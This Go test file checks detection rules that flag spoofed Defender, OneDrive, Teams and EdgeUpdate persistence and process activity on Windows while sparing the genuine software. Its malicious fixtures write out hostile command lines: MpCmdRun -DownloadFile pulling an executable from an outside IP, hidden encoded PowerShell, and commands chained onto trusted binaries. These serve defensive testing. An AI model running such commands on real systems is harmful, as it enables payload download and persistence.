func TestAntiFP_SuspiciousParentChildLineage_DefenderAndOneDrive(t *testing.T) {
	ts := mustTime("2026-04-10T10:00:00Z")
	r := suspiciousParentChildLineage{}

	benign := []model.Event{
		{
			ID: "def-1", EventType: model.EventProcessCreate, Timestamp: ts, Host: "WKSTN-1",
			ParentProcessName: "services.exe", ProcessName: "msmpeng.exe",
			ProcessPath: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MsMpEng.exe`,
		},
		{
			ID: "def-2", EventType: model.EventProcessCreate, Timestamp: ts, Host: "WKSTN-1",
			ParentProcessName: "services.exe", ProcessName: "mpdefendercoreservice.exe",
			ProcessPath: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MpDefenderCoreService.exe`,
		},
		{
			ID: "def-3", EventType: model.EventProcessCreate, Timestamp: ts, Host: "WKSTN-1",
			ParentProcessName: "services.exe", ProcessName: "nissrv.exe",
			ProcessPath: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\NisSrv.exe`,
		},
		{
			ID: "def-4", EventType: model.EventProcessCreate, Timestamp: ts, Host: "WKSTN-1",
			ParentProcessName: "services.exe", ProcessName: "mpcmdrun.exe",
			ProcessPath: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MpCmdRun.exe`,
		},
		{
			ID: "def-5", EventType: model.EventProcessCreate, Timestamp: ts, Host: "WKSTN-1",
			ParentProcessName: "svchost.exe", ProcessName: "msmpeng.exe",
			ProcessPath: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MsMpEng.exe`,
		},
		{
			ID: "od-1", EventType: model.EventProcessCreate, Timestamp: ts, Host: "WKSTN-1",
			ParentProcessName: "svchost.exe", ProcessName: "filecoauth.exe",
			ProcessPath: `C:\Users\alice\AppData\Local\Microsoft\OneDrive\24.100.0512.0001\FileCoAuth.exe`,
			CommandLine: `"C:\Users\alice\AppData\Local\Microsoft\OneDrive\24.100.0512.0001\FileCoAuth.exe" -Embedding`,
		},
	}
	if got := r.Evaluate(benign); len(got) != 0 {
		t.Fatalf("benign Defender/OneDrive lineage produced findings: %+v", got)
	}

	// Spoofed paths or malicious command lines must STILL alert HIGH.
	malicious := []model.Event{
		{
			ID: "mal-1", EventType: model.EventProcessCreate, Timestamp: ts, Host: "WKSTN-1",
			ParentProcessName: "services.exe", ProcessName: "msmpeng.exe",
			ProcessPath: `C:\ProgramData\FakeDefender\MsMpEng.exe`,
		},
		{
			ID: "mal-2", EventType: model.EventProcessCreate, Timestamp: ts, Host: "WKSTN-1",
			ParentProcessName: "services.exe", ProcessName: "mpcmdrun.exe",
			ProcessPath: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MpCmdRun.exe`,
			CommandLine: `MpCmdRun.exe -DownloadFile -url http://203.0.113.5/p.exe -path C:\Users\Public\p.exe`,
		},
		{
			ID: "mal-3", EventType: model.EventProcessCreate, Timestamp: ts, Host: "WKSTN-1",
			ParentProcessName: "svchost.exe", ProcessName: "filecoauth.exe",
			ProcessPath: `C:\Users\alice\AppData\Local\Temp\FileCoAuth.exe`,
		},
	}
	got := r.Evaluate(malicious)
	if len(got) != len(malicious) {
		t.Fatalf("got %d findings for malicious lookalikes, want %d: %+v", len(got), len(malicious), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh {
			t.Errorf("lookalike %q got severity %s, want high", f.Title, f.Severity)
		}
	}
}

func TestAntiFP_RegistryPersistenceExtended_PerUserSessionServices(t *testing.T) {
	ts := mustTime("2026-04-10T10:00:00Z")
	r := registryPersistenceExtended{}

	benign := []model.Event{
		{
			ID: "pu-1", EventType: model.EventRegistryPersistence, Timestamp: ts, Host: "WKSTN-1",
			RegistryPath: `HKLM\System\CurrentControlSet\Services\CDPUserSvc_127e03\ImagePath`,
			FilePath:     `%SystemRoot%\system32\svchost.exe -k UnistackSvcGroup`,
			Extra: map[string]string{
				"registry_persistence_type": "service_image_path",
				"value_data":                `%SystemRoot%\system32\svchost.exe -k UnistackSvcGroup`,
			},
		},
		{
			ID: "pu-2", EventType: model.EventRegistryPersistence, Timestamp: ts, Host: "WKSTN-1",
			RegistryPath: `HKLM\System\CurrentControlSet\Services\BcastDVRUserService_162cd05\ImagePath`,
			FilePath:     `C:\Windows\system32\svchost.exe -k BcastDVRUserService -p`,
			Extra: map[string]string{
				"registry_persistence_type": "service_image_path",
				"value_data":                `C:\Windows\system32\svchost.exe -k BcastDVRUserService -p`,
			},
		},
		{
			ID: "pu-3", EventType: model.EventRegistryPersistence, Timestamp: ts, Host: "WKSTN-1",
			RegistryPath: `HKLM\System\CurrentControlSet\Services\OneSyncSvc_deadbeef\ImagePath`,
			FilePath:     `%SystemRoot%\system32\svchost.exe -k UnistackSvcGroup`,
			Extra: map[string]string{
				"registry_persistence_type": "service_image_path",
			},
		},
	}
	if got := r.Evaluate(benign); len(got) != 0 {
		t.Fatalf("routine per-user session service clones produced findings: %+v", got)
	}

	// Malicious service with hex suffix pointing at non-svchost or chained shell must STILL fire.
	malicious := []model.Event{
		{
			ID: "mal-1", EventType: model.EventRegistryPersistence, Timestamp: ts, Host: "WKSTN-1",
			RegistryPath: `HKLM\System\CurrentControlSet\Services\CDPUserSvc_127e03\ImagePath`,
			FilePath:     `C:\Users\Public\backdoor.exe`,
			Extra: map[string]string{
				"registry_persistence_type": "service_image_path",
				"value_data":                `C:\Users\Public\backdoor.exe`,
			},
		},
		{
			ID: "mal-2", EventType: model.EventRegistryPersistence, Timestamp: ts, Host: "WKSTN-1",
			RegistryPath: `HKLM\System\CurrentControlSet\Services\WpnUserService_127e03\ImagePath`,
			FilePath:     `%SystemRoot%\system32\svchost.exe -k UnistackSvcGroup & cmd.exe /c whoami`,
			Extra: map[string]string{
				"registry_persistence_type": "service_image_path",
				"value_data":                `%SystemRoot%\system32\svchost.exe -k UnistackSvcGroup & cmd.exe /c whoami`,
			},
		},
	}
	if got := r.Evaluate(malicious); len(got) != 2 {
		t.Fatalf("malicious per-user service lookalikes got %d findings, want 2: %+v", len(got), got)
	}
}

func TestAntiFP_ExplicitCredentialUse_Grouped(t *testing.T) {
	base := mustTime("2026-04-10T10:00:00Z")
	var events []model.Event
	for i := 0; i < 50; i++ {
		events = append(events, model.Event{
			ID: "ec-" + string(rune('a'+i%26)) + "-" + string(rune('0'+i/26)), CaseID: "c1",
			EventType: model.EventLogonExplicitCreds, Host: "DC01", User: "Administrator",
			ProcessPath: `C:\Windows\System32\svchost.exe`,
			Timestamp:   base.Add(time.Duration(i) * time.Minute),
			Extra:       map[string]string{"target_user_name": "Administrator", "target_server_name": "DC01"},
		})
	}
	events = append(events, model.Event{
		ID: "ec-other", CaseID: "c1", EventType: model.EventLogonExplicitCreds, Host: "DC01",
		User: "alice", Timestamp: base,
		Extra: map[string]string{"target_user_name": "svc_backup", "target_server_name": "FILESRV"},
	})

	got := explicitCredentialUse{}.Evaluate(events)
	if len(got) != 2 {
		t.Fatalf("got %d findings, want 2 grouped findings: %+v", len(got), got)
	}
	var adminFinding *model.Finding
	for i := range got {
		if got[i].Severity != model.SeverityLow || got[i].Confidence != model.ConfidenceLow {
			t.Errorf("severity/confidence = %s/%s, want low/low", got[i].Severity, got[i].Confidence)
		}
		if len(got[i].SupportingEvents) > 1 {
			adminFinding = &got[i]
		}
	}
	if adminFinding == nil {
		t.Fatal("missing grouped Administrator -> Administrator finding")
	}
	if !adminFinding.FirstSeen.Equal(base) || !adminFinding.LastSeen.Equal(base.Add(49*time.Minute)) {
		t.Errorf("window = %v..%v, want full 50-event span", adminFinding.FirstSeen, adminFinding.LastSeen)
	}
}

func TestAntiFP_NewRegistryRunKey_DedupAndBenignExclusions(t *testing.T) {
	base := mustTime("2026-04-10T10:00:00Z")
	r := newRegistryRunKey{}

	benign := []model.Event{
		{
			ID: "od-1", CaseID: "c1", Host: "WKSTN-1", Timestamp: base,
			EventType: model.EventRegistryRunKey,
			FilePath:  `cmd.exe /c del /f /q "%LOCALAPPDATA%\Microsoft\OneDrive\StandaloneUpdater\OneDriveStandaloneUpdater.exe"`,
			Extra:     map[string]string{"value_name": "Delete Cached Standalone Update Binary"},
		},
		{
			ID: "od-2", CaseID: "c1", Host: "WKSTN-1", Timestamp: base.Add(time.Second),
			EventType: model.EventRegistryRunKey,
			FilePath:  `cmd.exe /q /c del /q "C:\Users\alice\AppData\Local\Microsoft\OneDrive\Update\OneDriveSetup.exe"`,
			Extra:     map[string]string{"value_name": "OneDriveSetup"},
		},
		{
			ID: "teams-1", CaseID: "c1", Host: "WKSTN-1", Timestamp: base.Add(2 * time.Second),
			EventType: model.EventRegistryRunKey,
			FilePath:  `C:\Users\alice\AppData\Local\Microsoft\Teams\Update.exe --processStart "Teams.exe" --process-start-args "--system-initiated"`,
			Extra:     map[string]string{"value_name": "com.squirrel.Teams.Teams"},
		},
	}
	if got := r.Evaluate(benign); len(got) != 0 {
		t.Fatalf("benign OneDrive/Teams Run keys produced findings: %+v", got)
	}

	// Identical Run keys deduplicate into 1 finding, while chained/malicious lookalikes still fire HIGH.
	mixed := []model.Event{
		{
			ID: "dup-1", CaseID: "c1", Host: "WKSTN-1", Timestamp: base,
			EventType: model.EventRegistryRunKey, FilePath: `C:\Users\alice\AppData\Local\Temp\beacon.exe`,
			Extra: map[string]string{"value_name": "Updater"},
		},
		{
			ID: "dup-2", CaseID: "c1", Host: "WKSTN-1", Timestamp: base.Add(5 * time.Minute),
			EventType: model.EventRegistryRunKey, FilePath: `C:\Users\alice\AppData\Local\Temp\beacon.exe`,
			Extra: map[string]string{"value_name": "Updater"},
		},
		{
			ID: "chain-1", CaseID: "c1", Host: "WKSTN-1", Timestamp: base,
			EventType: model.EventRegistryRunKey,
			FilePath:  `cmd.exe /c del /f /q "%LOCALAPPDATA%\Microsoft\OneDrive\StandaloneUpdater\OneDriveStandaloneUpdater.exe" && C:\Users\Public\evil.exe`,
			Extra:     map[string]string{"value_name": "FakeCleanup"},
		},
		{
			ID: "chain-2", CaseID: "c1", Host: "WKSTN-1", Timestamp: base,
			EventType: model.EventRegistryRunKey,
			FilePath:  `C:\Users\alice\AppData\Local\Microsoft\Teams\Update.exe --processStart "Teams.exe" && powershell -enc AAAA`,
			Extra:     map[string]string{"value_name": "FakeTeams"},
		},
	}
	got := r.Evaluate(mixed)
	if len(got) != 3 {
		t.Fatalf("got %d findings, want 3 (1 deduped Updater + 2 chained lookalikes): %+v", len(got), got)
	}
}

func TestAntiFP_NetworkAfterExecution_OneDriveSync(t *testing.T) {
	base := mustTime("2026-04-10T10:00:00Z")
	r := networkAfterExecution{}

	benign := []model.Event{
		{
			ID: "e1", CaseID: "c1", Host: "WKSTN-1", Timestamp: base, PID: 1001,
			EventType: model.EventProcessCreate, ProcessName: "microsoft.sharepoint.exe",
			ProcessPath: `C:\Users\alice\AppData\Local\Microsoft\OneDrive\24.100.0512.0001\Microsoft.SharePoint.exe`,
		},
		{
			ID: "n1", CaseID: "c1", Host: "WKSTN-1", Timestamp: base.Add(10 * time.Second), PID: 1001,
			EventType: model.EventNetworkConnection, ProcessName: "microsoft.sharepoint.exe", NetworkDest: "198.51.100.10",
		},
		{
			ID: "e2", CaseID: "c1", Host: "WKSTN-1", Timestamp: base, PID: 1002,
			EventType: model.EventProcessCreate, ProcessName: "onedrive.exe",
			ProcessPath: `C:\Users\alice\AppData\Local\Microsoft\OneDrive\OneDrive.exe`,
		},
		{
			ID: "n2", CaseID: "c1", Host: "WKSTN-1", Timestamp: base.Add(15 * time.Second), PID: 1002,
			EventType: model.EventNetworkConnection, ProcessName: "onedrive.exe", NetworkDest: "198.51.100.11",
		},
		{
			ID: "e3", CaseID: "c1", Host: "WKSTN-1", Timestamp: base, PID: 1003,
			EventType: model.EventProcessCreate, ProcessName: "onedrivestandaloneupdater.exe",
			ProcessPath: `C:\Users\alice\AppData\Local\Microsoft\OneDrive\OneDriveStandaloneUpdater.exe`,
		},
		{
			ID: "n3", CaseID: "c1", Host: "WKSTN-1", Timestamp: base.Add(20 * time.Second), PID: 1003,
			EventType: model.EventNetworkConnection, ProcessName: "onedrivestandaloneupdater.exe", NetworkDest: "198.51.100.12",
		},
	}
	if got := r.Evaluate(benign); len(got) != 0 {
		t.Fatalf("benign OneDrive sync produced findings: %+v", got)
	}

	// Spoofed OneDrive binary outside \AppData\Local\Microsoft\OneDrive\ MUST still fire HIGH.
	spoof := []model.Event{
		{
			ID: "es", CaseID: "c1", Host: "WKSTN-1", Timestamp: base, PID: 2001,
			EventType: model.EventProcessCreate, ProcessName: "onedrive.exe",
			ProcessPath: `C:\Users\alice\AppData\Local\Temp\OneDrive.exe`,
		},
		{
			ID: "ns", CaseID: "c1", Host: "WKSTN-1", Timestamp: base.Add(10 * time.Second), PID: 2001,
			EventType: model.EventNetworkConnection, ProcessName: "onedrive.exe", NetworkDest: "203.0.113.99",
		},
	}
	got := r.Evaluate(spoof)
	if len(got) != 1 || got[0].Severity != model.SeverityHigh {
		t.Fatalf("spoofed OneDrive binary got %+v, want 1 HIGH finding", got)
	}

	// Verified Defender Platform binaries making outbound telemetry/update connections
	// must NOT fire, while MpCmdRun.exe -DownloadFile MUST still fire HIGH.
	defBenign := []model.Event{
		{
			ID: "de1", CaseID: "c1", Host: "WKSTN-1", Timestamp: base, PID: 3001,
			EventType: model.EventProcessCreate, ProcessName: "mpdefendercoreservice.exe",
			ProcessPath: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MpDefenderCoreService.exe`,
		},
		{
			ID: "dn1", CaseID: "c1", Host: "WKSTN-1", Timestamp: base.Add(10 * time.Second), PID: 3001,
			EventType: model.EventNetworkConnection, ProcessName: "mpdefendercoreservice.exe", NetworkDest: "198.51.100.20",
		},
		{
			ID: "de2", CaseID: "c1", Host: "WKSTN-1", Timestamp: base, PID: 3002,
			EventType: model.EventProcessCreate, ProcessName: "msmpeng.exe",
			ProcessPath: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MsMpEng.exe`,
		},
		{
			ID: "dn2", CaseID: "c1", Host: "WKSTN-1", Timestamp: base.Add(10 * time.Second), PID: 3002,
			EventType: model.EventNetworkConnection, ProcessName: "msmpeng.exe", NetworkDest: "198.51.100.21",
		},
	}
	if got := r.Evaluate(defBenign); len(got) != 0 {
		t.Fatalf("benign Defender Platform network activity produced findings: %+v", got)
	}

	defMal := []model.Event{
		{
			ID: "dm1", CaseID: "c1", Host: "WKSTN-1", Timestamp: base, PID: 3003,
			EventType: model.EventProcessCreate, ProcessName: "mpcmdrun.exe",
			ProcessPath: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MpCmdRun.exe`,
			CommandLine: `MpCmdRun.exe -DownloadFile -url http://203.0.113.5/a.exe -path C:\Users\Public\a.exe`,
		},
		{
			ID: "dmn1", CaseID: "c1", Host: "WKSTN-1", Timestamp: base.Add(5 * time.Second), PID: 3003,
			EventType: model.EventNetworkConnection, ProcessName: "mpcmdrun.exe", NetworkDest: "203.0.113.5",
		},
	}
	if got := r.Evaluate(defMal); len(got) != 1 || got[0].Severity != model.SeverityHigh {
		t.Fatalf("MpCmdRun -DownloadFile got %+v, want 1 HIGH finding", got)
	}
}

func TestAntiFP_ServicePersistence_DefenderPlatformServices(t *testing.T) {
	ts := mustTime("2026-04-10T10:00:00Z")
	r := servicePersistence{}

	benign := []model.Event{
		{
			ID: "ds-1", EventType: model.EventServiceInstall, Timestamp: ts, Host: "WKSTN-1",
			FilePath: `"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MpDefenderCoreService.exe"`,
			Extra:    map[string]string{"service_name": "Microsoft Defender Core Service"},
		},
		{
			ID: "ds-2", EventType: model.EventServiceInstall, Timestamp: ts, Host: "WKSTN-1",
			FilePath: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MsMpEng.exe`,
			Extra:    map[string]string{"service_name": "WinDefend"},
		},
		{
			ID: "ds-3", EventType: model.EventServiceInstall, Timestamp: ts, Host: "WKSTN-1",
			FilePath: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\NisSrv.exe`,
			Extra:    map[string]string{"service_name": "WdNisSvc"},
		},
	}
	if got := r.Evaluate(benign); len(got) != 0 {
		t.Fatalf("benign Defender Platform service installs produced findings: %+v", got)
	}

	// Chained args or non-Defender paths must STILL fire HIGH.
	malicious := []model.Event{
		{
			ID: "dm-1", EventType: model.EventServiceInstall, Timestamp: ts, Host: "WKSTN-1",
			FilePath: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MpCmdRun.exe -DownloadFile -url http://203.0.113.5/x`,
			Extra:    map[string]string{"service_name": "Microsoft Defender Core Service"},
		},
		{
			ID: "dm-2", EventType: model.EventServiceInstall, Timestamp: ts, Host: "WKSTN-1",
			FilePath: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MsMpEng.exe && cmd.exe /c calc.exe`,
			Extra:    map[string]string{"service_name": "WinDefend"},
		},
	}
	if got := r.Evaluate(malicious); len(got) != 2 {
		t.Fatalf("malicious Defender service lookalikes got %d findings, want 2: %+v", len(got), got)
	}
}

func TestAntiFP_NewScheduledTask_StockWindowsAndMicrosoftUpdaters(t *testing.T) {
	ts := mustTime("2026-04-10T10:00:00Z")
	r := newScheduledTask{}

	benignSnapshots := []model.Event{
		// Stock COM-handler task under \Microsoft\Windows\
		{
			ID: "st-com", CaseID: "c1", Host: "WKSTN-1", Timestamp: ts,
			EventType: model.EventScheduledTaskCreate, ArtifactType: model.ArtifactScheduledTask,
			Extra: map[string]string{
				"task_name":        "KeyPreGenTask",
				"task_path":        `\Microsoft\Windows\CertificateServicesClient\KeyPreGenTask`,
				"task_actions_xml": `<ComHandler><ClassId>{B1AEC16F-2383-4852-B0E9-8F0B1DC66B4D}</ClassId></ComHandler>`,
				"evidence_kind":    "task_configuration",
			},
		},
		// Stock System32 OS binary task under \Microsoft\Windows\
		{
			ID: "st-sys32", CaseID: "c1", Host: "WKSTN-1", Timestamp: ts,
			EventType: model.EventScheduledTaskCreate, ArtifactType: model.ArtifactScheduledTask,
			ProcessName: "musnotification.exe",
			CommandLine: `%windir%\system32\MusNotification.exe`,
			Extra: map[string]string{
				"task_name":     "MusUx_UpdateInterval",
				"task_path":     `\Microsoft\Windows\UpdateOrchestrator\MusUx_UpdateInterval`,
				"evidence_kind": "task_configuration",
			},
		},
		// Stock .NET Framework NGEN task under \Microsoft\Windows\
		{
			ID: "st-ngen", CaseID: "c1", Host: "WKSTN-1", Timestamp: ts,
			EventType: model.EventScheduledTaskCreate, ArtifactType: model.ArtifactScheduledTask,
			ProcessName: "ngen.exe",
			CommandLine: `%windir%\Microsoft.NET\Framework64\v4.0.30319\ngen.exe ExecuteQueuedItems`,
			Extra: map[string]string{
				"task_name":     ".NET Framework NGEN v4.0.30319 64",
				"task_path":     `\Microsoft\Windows\.NET Framework\.NET Framework NGEN v4.0.30319 64`,
				"evidence_kind": "task_configuration",
			},
		},
		// Stock Windows Defender maintenance task under \Microsoft\Windows\Windows Defender\
		{
			ID: "st-def", CaseID: "c1", Host: "WKSTN-1", Timestamp: ts,
			EventType: model.EventScheduledTaskCreate, ArtifactType: model.ArtifactScheduledTask,
			ProcessName: "mpcmdrun.exe",
			CommandLine: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MpCmdRun.exe -IdleTask -TaskName WdCacheMaintenance`,
			Extra: map[string]string{
				"task_name":     "Windows Defender Cache Maintenance",
				"task_path":     `\Microsoft\Windows\Windows Defender\Windows Defender Cache Maintenance`,
				"evidence_kind": "task_configuration",
			},
		},
		// Stock XblGameSave COM handler task
		{
			ID: "st-xbl", CaseID: "c1", Host: "WKSTN-1", Timestamp: ts,
			EventType: model.EventScheduledTaskCreate, ArtifactType: model.ArtifactTaskCache,
			Extra: map[string]string{
				"task_name":         "XblGameSaveTask",
				"task_path":         `\Microsoft\XblGameSave\XblGameSaveTask`,
				"com_handler_clsid": "{12345678-1234-1234-1234-1234567890ab}",
			},
		},
		// Stock per-user OneDrive Startup / Reporting / Standalone Update tasks
		{
			ID: "st-od1", CaseID: "c1", Host: "WKSTN-1", Timestamp: ts,
			EventType: model.EventScheduledTaskCreate, ArtifactType: model.ArtifactScheduledTask,
			ProcessName: "onedrive.exe",
			CommandLine: `"C:\Users\alice\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background`,
			Extra: map[string]string{
				"task_name":     "OneDrive Startup Task-S-1-5-21-1000-2000-3000-1001",
				"task_path":     `\OneDrive Startup Task-S-1-5-21-1000-2000-3000-1001`,
				"evidence_kind": "task_configuration",
			},
		},
		{
			ID: "st-od2", CaseID: "c1", Host: "WKSTN-1", Timestamp: ts,
			EventType: model.EventScheduledTaskCreate, ArtifactType: model.ArtifactScheduledTask,
			ProcessName: "onedrivestandaloneupdater.exe",
			CommandLine: `C:\Users\alice\AppData\Local\Microsoft\OneDrive\OneDriveStandaloneUpdater.exe /reporting`,
			Extra: map[string]string{
				"task_name":     "OneDrive Reporting Task-S-1-5-21-1000-2000-3000-1001",
				"task_path":     `\OneDrive Reporting Task-S-1-5-21-1000-2000-3000-1001`,
				"evidence_kind": "task_configuration",
			},
		},
		// Stock per-user MicrosoftEdgeUpdate Core/UA tasks
		{
			ID: "st-edge1", CaseID: "c1", Host: "WKSTN-1", Timestamp: ts,
			EventType: model.EventScheduledTaskCreate, ArtifactType: model.ArtifactScheduledTask,
			ProcessName: "microsoftedgeupdate.exe",
			CommandLine: `C:\Users\alice\AppData\Local\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe /c`,
			Extra: map[string]string{
				"task_name":     "MicrosoftEdgeUpdateTaskUserS-1-5-21-1000Core",
				"task_path":     `\MicrosoftEdgeUpdateTaskUserS-1-5-21-1000Core`,
				"evidence_kind": "task_configuration",
			},
		},
		{
			ID: "st-edge2", CaseID: "c1", Host: "WKSTN-1", Timestamp: ts,
			EventType: model.EventScheduledTaskCreate, ArtifactType: model.ArtifactScheduledTask,
			ProcessName: "microsoftedgeupdate.exe",
			CommandLine: `"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe" /ua /installsource scheduler`,
			Extra: map[string]string{
				"task_name":     "MicrosoftEdgeUpdateTaskUserS-1-5-21-1000UA",
				"task_path":     `\MicrosoftEdgeUpdateTaskUserS-1-5-21-1000UA`,
				"evidence_kind": "task_configuration",
			},
		},
	}
	if got := r.Evaluate(benignSnapshots); len(got) != 0 {
		t.Fatalf("stock Windows/OneDrive/EdgeUpdate tasks produced findings: %+v", got)
	}

	// Malicious tasks hidden inside \Microsoft\Windows\, live Security 4698 creations,
	// or hijacked OneDrive/EdgeUpdate tasks MUST STILL fire!
	mustFire := []model.Event{
		// Attacker hiding PowerShell encoded command inside \Microsoft\Windows\
		{
			ID: "mal-ps", CaseID: "c1", Host: "WKSTN-1", Timestamp: ts,
			EventType: model.EventScheduledTaskCreate, ArtifactType: model.ArtifactScheduledTask,
			ProcessName: "powershell.exe",
			CommandLine: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -w hidden -enc AAAA`,
			Extra: map[string]string{
				"task_name":     "UpdateHelper",
				"task_path":     `\Microsoft\Windows\UpdateOrchestrator\UpdateHelper`,
				"evidence_kind": "task_configuration",
			},
		},
		// Attacker hiding cmd.exe /c inside \Microsoft\Windows\
		{
			ID: "mal-cmd", CaseID: "c1", Host: "WKSTN-1", Timestamp: ts,
			EventType: model.EventScheduledTaskCreate, ArtifactType: model.ArtifactScheduledTask,
			ProcessName: "cmd.exe",
			CommandLine: `C:\Windows\System32\cmd.exe /c whoami`,
			Extra: map[string]string{
				"task_name":     "CmdTask",
				"task_path":     `\Microsoft\Windows\Maintenance\CmdTask`,
				"evidence_kind": "task_configuration",
			},
		},
		// Attacker hiding user-writable executable inside \Microsoft\Windows\
		{
			ID: "mal-temp", CaseID: "c1", Host: "WKSTN-1", Timestamp: ts,
			EventType: model.EventScheduledTaskCreate, ArtifactType: model.ArtifactScheduledTask,
			ProcessName: "beacon.exe",
			CommandLine: `C:\Users\Public\beacon.exe`,
			Extra: map[string]string{
				"task_name":     "SyncTask",
				"task_path":     `\Microsoft\Windows\NetTrace\SyncTask`,
				"evidence_kind": "task_configuration",
			},
		},
		// Hijacked OneDrive task pointing to Temp
		{
			ID: "mal-od-spoof", CaseID: "c1", Host: "WKSTN-1", Timestamp: ts,
			EventType: model.EventScheduledTaskCreate, ArtifactType: model.ArtifactScheduledTask,
			ProcessName: "onedrive.exe",
			CommandLine: `C:\Users\alice\AppData\Local\Temp\OneDrive.exe /background`,
			Extra: map[string]string{
				"task_name":     "OneDrive Startup Task-S-1-5-21-1000-2000-3000-1001",
				"task_path":     `\OneDrive Startup Task-S-1-5-21-1000-2000-3000-1001`,
				"evidence_kind": "task_configuration",
			},
		},
		// Hijacked EdgeUpdate task with chained command
		{
			ID: "mal-edge-chain", CaseID: "c1", Host: "WKSTN-1", Timestamp: ts,
			EventType: model.EventScheduledTaskCreate, ArtifactType: model.ArtifactScheduledTask,
			ProcessName: "microsoftedgeupdate.exe",
			CommandLine: `C:\Users\alice\AppData\Local\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe /c && calc.exe`,
			Extra: map[string]string{
				"task_name":     "MicrosoftEdgeUpdateTaskUserS-1-5-21-1000Core",
				"task_path":     `\MicrosoftEdgeUpdateTaskUserS-1-5-21-1000Core`,
				"evidence_kind": "task_configuration",
			},
		},
		// Live Security 4698 creation event MUST NOT be suppressed even under \Microsoft\Windows\
		{
			ID: "live-4698", CaseID: "c1", Host: "WKSTN-1", Timestamp: ts,
			EventType: model.EventScheduledTaskCreate, ArtifactType: model.ArtifactWindowsEventLog,
			EventID: 4698,
			Extra: map[string]string{
				"task_name": `\Microsoft\Windows\UpdateOrchestrator\NewTask`,
				"task_path": `\Microsoft\Windows\UpdateOrchestrator\NewTask`,
				"action":    "task_created",
			},
		},
	}
	got := r.Evaluate(mustFire)
	if len(got) != len(mustFire) {
		t.Fatalf("got %d findings for malicious/live scheduled tasks, want %d: %+v", len(got), len(mustFire), got)
	}
}

func TestAntiFP_NewRegistryRunKey_OneDriveAndEdgeUpdateExtensions(t *testing.T) {
	base := mustTime("2026-04-10T10:00:00Z")
	r := newRegistryRunKey{}

	benign := []model.Event{
		{
			ID: "od-bg", CaseID: "c1", Host: "WKSTN-1", Timestamp: base,
			EventType: model.EventRegistryRunKey,
			FilePath:  `"C:\Users\alice\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background`,
			Extra:     map[string]string{"value_name": "OneDrive"},
		},
		{
			ID: "od-su-del", CaseID: "c1", Host: "WKSTN-1", Timestamp: base.Add(time.Second),
			EventType: model.EventRegistryRunKey,
			FilePath:  `C:\Windows\system32\cmd.exe /q /c del /q "C:\Users\alice\AppData\Local\Microsoft\OneDrive\StandaloneUpdater\OneDriveSetup.exe"`,
			Extra:     map[string]string{"value_name": "Delete Cached Standalone Update Binary"},
		},
		{
			ID: "edge-core", CaseID: "c1", Host: "WKSTN-1", Timestamp: base.Add(2 * time.Second),
			EventType: model.EventRegistryRunKey,
			FilePath:  `"C:\Users\alice\AppData\Local\Microsoft\EdgeUpdate\1.3.195.25\MicrosoftEdgeUpdateCore.exe"`,
			Extra:     map[string]string{"value_name": "MicrosoftEdgeAutoLaunch_ABC"},
		},
	}
	if got := r.Evaluate(benign); len(got) != 0 {
		t.Fatalf("benign OneDrive/EdgeUpdate Run keys produced findings: %+v", got)
	}

	malicious := []model.Event{
		{
			ID: "od-spoof", CaseID: "c1", Host: "WKSTN-1", Timestamp: base,
			EventType: model.EventRegistryRunKey,
			FilePath:  `"C:\Users\alice\AppData\Local\Temp\OneDrive.exe" /background`,
			Extra:     map[string]string{"value_name": "OneDrive"},
		},
		{
			ID: "od-chain", CaseID: "c1", Host: "WKSTN-1", Timestamp: base,
			EventType: model.EventRegistryRunKey,
			FilePath:  `C:\Windows\system32\cmd.exe /q /c del /q "C:\Users\alice\AppData\Local\Microsoft\OneDrive\StandaloneUpdater\OneDriveSetup.exe" & powershell -enc AAAA`,
			Extra:     map[string]string{"value_name": "OneDriveCleanup"},
		},
		{
			ID: "edge-spoof", CaseID: "c1", Host: "WKSTN-1", Timestamp: base,
			EventType: model.EventRegistryRunKey,
			FilePath:  `C:\Users\alice\AppData\Local\Microsoft\EdgeUpdate\1.3.195.25\MicrosoftEdgeUpdateCore.exe && C:\Users\Public\a.exe`,
			Extra:     map[string]string{"value_name": "EdgeCore"},
		},
	}
	got := r.Evaluate(malicious)
	if len(got) != len(malicious) {
		t.Fatalf("malicious OneDrive/EdgeUpdate lookalikes got %d findings, want %d: %+v", len(got), len(malicious), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh {
			t.Errorf("lookalike %q got severity %s, want high", f.Title, f.Severity)
		}
	}
}

func TestAntiFP_NetworkAfterExecution_OneDriveSetupFileCoAuthEdgeGoogle(t *testing.T) {
	base := mustTime("2026-04-10T10:00:00Z")
	r := networkAfterExecution{}

	benign := []model.Event{
		{
			ID: "p1", CaseID: "c1", Host: "WKSTN-1", Timestamp: base, PID: 4001,
			EventType: model.EventProcessCreate, ProcessName: "onedrivesetup.exe",
			ProcessPath: `C:\Users\alice\AppData\Local\Microsoft\OneDrive\StandaloneUpdater\OneDriveSetup.exe`,
		},
		{
			ID: "n1", CaseID: "c1", Host: "WKSTN-1", Timestamp: base.Add(5 * time.Second), PID: 4001,
			EventType: model.EventNetworkConnection, ProcessName: "onedrivesetup.exe", NetworkDest: "198.51.100.30",
		},
		{
